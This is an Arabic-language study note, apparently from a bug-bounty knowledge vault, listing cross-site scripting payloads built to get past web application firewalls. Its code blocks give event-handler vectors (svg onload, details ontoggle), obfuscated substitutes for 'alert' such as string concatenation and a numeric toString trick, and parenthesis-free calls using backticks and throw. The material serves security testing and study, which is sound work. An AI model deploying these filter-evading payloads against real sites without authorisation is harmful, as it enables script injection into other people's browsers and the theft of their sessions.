> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[08-client-side-vulnerabilities/README|💻 ثغرات جانب العميل]] / [[08-client-side-vulnerabilities/01-xss/README|📁 01-xss]]

---

# 🛡️ تجاوز الجدران النارية وفلاتر WAF (WAF Bypass Payloads)

> **المرحلة**: 08.1 | **الخطورة**: High | **متوسط المكافأة**: $1,000 - $4,000

---

## ⚡ أشهر التجاوزات عند حظر `<script>` و `alert`:

### 1. بدائل الوسوم وأحداث الماوس المبتكرة:
```html
<svg/onload=alert(1)>
<video><source onerror=alert(1)>
<body onpageshow=alert(1)>
<details open ontoggle=alert(1)>
<d3v/onpointerover=alert(1)>Hover me
```

### 2. بدائل `alert` عند حظر الكلمة:
```javascript
confirm(1)
prompt(1)
print()
[1].map(alert)
window['al'+'ert'](1)
top[8680439..toString(30)](1)
```

### 3. إخفاء الأقواس عند حظر `()`:
```html
<svg onload="alert`1`">
<script>onerror=alert;throw 1</script>
```
